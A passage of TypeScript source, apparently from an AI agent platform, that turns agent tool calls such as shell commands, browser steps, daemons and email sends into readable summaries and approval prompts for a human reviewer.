      return `Search conversations for “${fmtVal(a.query)}”`;
    case "chats.read":
      return `Read conversation ${fmtVal(a.id)}`;
    case "chats.create":
      return `Start conversation “${fmtVal(a.title)}”`;
    case "chats.dispatch":
      return `Hand work to conversation ${fmtVal(a.id)}`;
    case "chats.archive":
      return a.archived === false ? `Bring back chat ${fmtVal(a.id)}` : `Archive chat ${fmtVal(a.id)}`;
    case "blobs.list":
      return "List the blobs";
    case "blobs.create":
      return `Make the blob ${fmtVal(a.name)}${typeof a.description === "string" && a.description ? `: ${a.description}` : ""}`;
    case "blobs.dispatch":
      return `Hand work to the blob ${fmtVal(a.agent)}${typeof a.project === "string" && a.project ? ` in ${a.project}` : ""}`;
    case "blobs.pause":
      return `Pause the blob ${fmtVal(a.name)}`;
    case "blobs.resume":
      return `Resume the blob ${fmtVal(a.name)}`;
    case "blobs.remove":
      return `Remove the blob ${named("blob", a.name)}`;
    case "chats.handoff": {
      const brief = typeof a.brief === "string" ? a.brief.replace(/\s+/g, " ").trim() : "";
      return `Hand off to ${fmtVal(a.to)}: ${brief.length > 90 ? `${brief.slice(0, 89)}…` : brief}`;
    }
    case "chats.congregate":
      return `Gather from ${Array.isArray(a.targets) ? a.targets.length : "several"} conversations`;
    case "artifacts.get":
      return `Read artifact ${fmtVal(a.id)}`;
    case "artifacts.list":
      return "List artifacts";
    case "systems.project_list":
      return "List projects";
    case "memory.remember":
      return `Remember ${fmtVal(a.key)}`;
    case "memory.recall":
      return a.query ? `Recall “${fmtVal(a.query)}”` : "Recall knowledge";
    case "memory.forget":
      return `Forget ${fmtVal(a.key)}`;
    case "memory.tags":
      return "List knowledge tags";
    case "cron.list":
      return "List schedules";
    case "cron.check":
      return a.found === undefined ? `${fmtVal(a.skill)} looked first` : `${fmtVal(a.skill)} found: ${fmtVal(a.found)}`;
    case "cron.set_check":
      return a.skill === null ? `Take the check off ${named("schedule", a.id, `#${fmtVal(a.id)}`)}` : `Have ${fmtVal(a.skill)} look first for ${named("schedule", a.id, `#${fmtVal(a.id)}`)}`;
    case "cron.remove":
      return `Delete the schedule ${named("schedule", a.id, `#${fmtVal(a.id)}`)}`;
    case "skills.run":
      return `Run skill ${fmtVal(a.entry)} for real`;
    // The risky ones most often waiting on an approval. Each says the
    // thing it would do, so "risky tool" is never the whole card.
    case "shell.run":
      // First, so no surface that cuts a long line cuts it off.
      return `Run${a.sockets === "outside" ? " outside the sandbox" : ""}: ${fmtVal(a.command)}${a.cwd || (where && where.home.folder !== "") ? ` (in ${at(a.cwd, "change")})` : ""}${a.writes === "workspace" ? ", writing anywhere in the workspace" : ""}`;
    case "cron.run":
      return `Run the schedule ${named("schedule", a.id, `#${fmtVal(a.id)}`)} now`;
    case "builds.run":
      return `Start a build in ${fmtVal(a.dir)}: ${fmtVal(a.task)}`;
    case "mcp.trust":
      return `${a.changed ? "Changed server" : a.first === true ? "Server" : "New server"} in mcp.json: ${fmtVal(a.server)}`;
    case "daemons.create":
      return `Create daemon “${fmtVal(a.name)}”: ${fmtVal(a.runtime)} ${fmtVal(a.entry)}${Array.isArray(a.args) && a.args.length ? ` ${fmtVal(a.args.join(" "))}` : ""}`;
    case "daemons.start":
      return `Start daemon #${fmtVal(a.id)}`;
    case "daemons.stop":
      return `Stop daemon #${fmtVal(a.id)}`;
    case "daemons.remove":
      return `Remove daemon #${fmtVal(a.id)}`;
    case "daemons.logs":
      return `Read daemon #${fmtVal(a.id)}'s log`;
    case "systems.project_delete":
      return `Delete project ${fmtVal(a.project)} and everything in it`;
    case "chats.project":
      return `Stand up project “${fmtVal(a.name)}”${a.goal ? `: ${fmtVal(a.goal)}` : ""}`;
    case "modules.create":
      return `Scaffold module “${fmtVal(a.name)}”`;
    case "modules.promote":
      return `Promote project ${fmtVal(a.project)} to a blueprint`;
    case "modules.instantiate":
      return `New instance “${fmtVal(a.name)}” of ${fmtVal(a.module)}`;
    case "skills.create":
      return `Write ${fmtVal(a.kind)} skill “${fmtVal(a.name)}”`;
    case "skills.use":
      return `Load skill ${fmtVal(a.name)}`;
    case "skills.commit":
      // Queued by the promoter with the entry path, not the name: the card said "Commit skill —".
      return `Commit skill ${fmtVal(a.name ?? skillNameOf(a.entry))}`;
    default:
      break;
  }
  if (tool.startsWith("computer.")) return computerStep(tool, a, platform);
  if (tool === "chrome.start") return `Work in your Chrome${typeof a.chrome === "string" ? ` (${a.chrome})` : ""}: ${fmtVal(a.task)}`;
  if (tool === "chrome.end") return "Give your Chrome back";
  if (tool === "chrome.page") return "Read the page beside the panel";
  if (tool === "python.run") {
    if (typeof a.code !== "string") return `Run Python: ${fmtVal(a.code)}`;
    const lines = a.code.split("\n").filter((l) => l.trim());
    return `Run Python${lines.length > 1 ? `, ${lines.length} lines` : ""}: ${fmtVal((lines[0] ?? "").trim())}`;
  }
  if (tool === "tex.pdf") return `Typeset ${at(a.path, "change")} as a PDF`;
  // KOS's own browser tools: a visit, a run of steps, or the owner's hands.
  if (tool === "browser.visit") {
    // One visit may take several pages; the card names them all.
    const urls = [...(typeof a.url === "string" && a.url ? [a.url] : []), ...(Array.isArray(a.urls) ? a.urls.filter((u): u is string => typeof u === "string" && u !== "") : [])];
    return `Visit ${urls.length ? urls.join(", ") : fmtVal(a.url)}`;
  }
  if (tool === "browser.handoff") return `Needs your hands: ${fmtVal(a.reason)}`;
  if (tool === "browser.look") return "Look at the page";
  if (tool === "browser.eval") return `Run script in the page: ${fmtVal(a.code)}`;
  if (tool === "browser.tabs") return "List the browser's tabs";
  if (tool === "browser.use_tab") return `Switch to tab ${fmtVal(a.tab)}`;
  if (tool === "browser.new_tab") return a.url !== undefined ? `Open a new tab at ${fmtVal(a.url)}` : "Open a new tab";
  if (tool === "browser.watch") return `Watch ${fmtVal(a.name ?? a.url)} for change`;
  if (tool === "browser.act") return withIntent(a.intent, actParts(tool, a, platform, targets));
  // The old engine's actions, as transcripts from before KOS drove the
  // browser itself still hold them.
  const browser = /^mcp\.[^.]+\.agent_browser_(.+)$/.exec(tool);
  if (browser) {
    const action = browser[1]!;
    const where = a.selector !== undefined ? fmtVal(a.selector) : a.url !== undefined ? fmtVal(a.url) : "";
    switch (action) {
      case "open":
        return `Open ${where || "a page"}`;
      case "click":
        return `Click ${where}`;
      case "fill":
        return `Fill ${where} with “${fmtVal(a.value ?? a.text)}”`;
      case "type":
      case "keyboard_type":
      case "keyboard_insert_text":
        return `Type “${fmtVal(a.text)}”${where ? ` into ${where}` : ""}`;
      case "press":
        return `Press ${fmtVal(a.key)}`;
      case "select":
        return `Select ${fmtVal(a.value ?? a.values)} in ${where}`;
      case "check":
        return `Check ${where}`;
      case "uncheck":
        return `Uncheck ${where}`;
      case "scroll":
        return `Scroll ${fmtVal(a.direction ?? "down")}`;
      case "eval":
        return `Run script in the page: ${fmtVal(a.script ?? a.expression)}`;
      case "tab_new":
        return `Open a new tab${a.url !== undefined ? ` at ${fmtVal(a.url)}` : ""}`;
      case "tab_close":
        return "Close the tab";
      default:
        return `${action.replace(/_/g, " ")}${where ? ` ${where}` : ""}`;
    }
  }
  // A mail server's send, as the email it is: to whom, about what.
  if (/^mcp\.[^.]+\.(send_email|email_send)$/.test(tool)) {
    const to = Array.isArray(a.to) ? a.to.join(", ") : a.to;
    return `Email ${fmtVal(to)}${typeof a.subject === "string" && a.subject ? `: “${truncate(a.subject, 80)}”` : ""}`;
  }
  const given = Object.keys(a);
  const keys = given.slice(0, 3);
  // A server's tool, named mcp.<server>.<tool>: say whose it is.
  const mcp = /^mcp\.([^.]+)\.(.+)$/.exec(tool);
  const head = mcp ? `${namedAsRead(mcp[2]!) ? "Use " : ""}${mcp[2]} on ${mcp[1]}` : tool;
  if (keys.length === 0) return head;
  const bits = keys.map((k) => `${k}=${fmtVal(a[k])}`).join(", ");
  return `${head}: ${bits}${given.length > keys.length ? `, and ${given.length - keys.length} more` : ""}`;
}

/** Multi-line detail block for embeds / cards (key: value). */
export function detailLines(
  tool: string,
  args: string | Record<string, unknown>,
  names?: ActionNames,
  where?: ActionHome,
): string[] {
  const a = headArgs(args);
  const lines: string[] = [];
  // Prefer a short summary line first.
  lines.push(summarizeAction(tool, a, names, where));
  // A step said by its purpose keeps how it does it in view: an approval
  // is given for the clicks, not for the model's account of them.
  const mechanics = stepMechanics(tool, a);
  if (mechanics) lines.push(mechanics);
  // A fixed post's stamp is KOS's bookkeeping, and the post is the summary already.
  const stamp = tool === "notify" && a.template === true ? new Set(["run", "heldRow", "post"]) : new Set<string>();
  const shown = Object.keys(a).filter((k) => !stamp.has(k));
  const keys = shown.slice(0, MAX_FIELDS);
  for (const k of keys) {
    // The id as written, and its name beside it where one is known.
    const kind = kindOfField(tool, k);
    const name = kind && typeof a[k] === "string" ? names?.(kind, a[k] as string) : undefined;
    lines.push(`${k}: ${fmtVal(a[k])}${name && name !== a[k] ? ` (${name})` : ""}`);
  }
  if (shown.length > MAX_FIELDS) {
    lines.push(`…+${shown.length - MAX_FIELDS} more fields`);
  }
  return lines;
}

/** Discord/message-safe body for an approval prompt (no raw JSON blob). */
export function formatApprovalPrompt(
  id: string | number,
  tool: string,
  args: string | Record<string, unknown>,
  reason?: string | null,
  names?: ActionNames,
): string {
  const summary = summarizeAction(tool, args, names);
  const lines = [
    `**Approval needed** · pending \`#${id}\``,
    "",
    summary,
  ];
  if (reason) lines.push(`_Reason: ${reason}_`);
  lines.push("", "Use the buttons below.");
  return lines.join("\n");
}
